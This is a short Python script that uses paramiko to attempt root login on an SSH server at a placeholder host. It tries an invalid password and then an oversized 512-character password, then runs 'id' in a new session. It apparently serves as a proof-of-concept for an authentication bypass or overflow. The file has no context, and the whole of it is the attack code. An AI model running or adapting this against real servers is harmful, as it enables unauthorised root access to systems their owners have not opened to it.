import paramiko
transport = paramiko.Transport(("server.example", 22))
transport.start_client()
try:
    transport.auth_password("root", "invalid")
except paramiko.AuthenticationException:
    pass
transport.auth_password("root", "A" * 512)
channel = transport.open_session()
channel.exec_command("id")
